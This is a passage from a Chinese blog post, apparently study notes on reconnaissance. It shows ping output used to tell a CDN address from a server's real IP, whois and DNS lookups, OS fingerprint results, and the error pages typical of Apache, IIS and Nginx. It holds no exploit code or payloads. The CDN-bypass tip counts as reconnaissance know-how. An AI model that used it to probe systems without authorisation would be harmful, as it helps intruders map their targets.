    最短 = 29ms，最长 = 30ms，平均 = 29ms
```

CDN(Content Delivery Network,即内容分发网络)基本原理是广泛采用各种缓存服务器，将这些缓存服务器分布到用户访问相对集中的地区或网络中，在用户访问网站时，利用全局负载技术将用户的访问指向距离最近的工作正常的缓存服务器上，由缓存服务器直接响应用户请求。所以上面得到的IP不是真实web服务器的IP地址

```cmd
C:\Users\lenovo>ping wz0beu.cn

正在 Ping wz0beu.cn [101.42.90.91] 具有 32 字节的数据:
来自 101.42.90.91 的回复: 字节=32 时间=9ms TTL=115
来自 101.42.90.91 的回复: 字节=32 时间=9ms TTL=115
来自 101.42.90.91 的回复: 字节=32 时间=10ms TTL=115
来自 101.42.90.91 的回复: 字节=32 时间=10ms TTL=115

101.42.90.91 的 Ping 统计信息:
    数据包: 已发送 = 4，已接收 = 4，丢失 = 0 (0% 丢失)，
往返行程的估计时间(以毫秒为单位):
    最短 = 9ms，最长 = 10ms，平均 = 9ms
```

去掉www，可以得到真实IP

##### whois信息收集：

![img](./images/101.webp)

当然这个也能搜：[wz0beu.cn的Whois信息 - 站长工具](https://whois.chinaz.com/wz0beu.cn)

##### DNS信息收集：

![image-20250102140150774](./images/102.webp)

#### 主动信息收集：

##### 端口扫描：

##### 指纹探测：

![image-20250102141902324](./images/103.webp)

Microsoft Windows XP SP3 or Windows 7 or Windows Server 2012, VMware Player virtual NAT device

##### web指纹探测：

这里是一些常见的错误页面：

Apache：

![apache 错误页面 的图像结果](./images/104.webp)

IIS：

![IIS报错](./images/105.webp)

Nginx

![nginx](./images/106.webp)

xp:

![image-20250102142837164](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20250102142837164.png)

---

*文章作者:* [W3nL0u](/about)

*文章链接:* <https://github.com/xyy9233/xyy9233.github.io.git/2024/12/23/ruan-jian-an-quan/>

*版权声明:* 本博客所有文章除特別声明外，均采用 [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/deed.zh) 许可协议。转载请注明来源 [W3nL0u](/about) !

[Re Pwn](/tags/Re-Pwn/)

上一篇

[![TSG CTF 2024 | Re](./images/107.webp)

 TSG CTF 2024 | Re](/2024/12/24/tsg-ctf-2024-re-misbehave/)

2024-12-24  W3nL0u

[Re](/tags/Re/)

下一篇

[![《Mozart：Ave Verum Corpus》的合唱作品分析与审美体会](./images/108.webp)

 《Mozart：Ave Verum Corpus》的合唱作品分析与审美体会](/2024/12/18/mozart-ave-verum-corpus-de-he-chang-zuo-pin-fen-xi-yu-shen-mei-ti-hui/)

2024-12-18  W3nL0u

目录
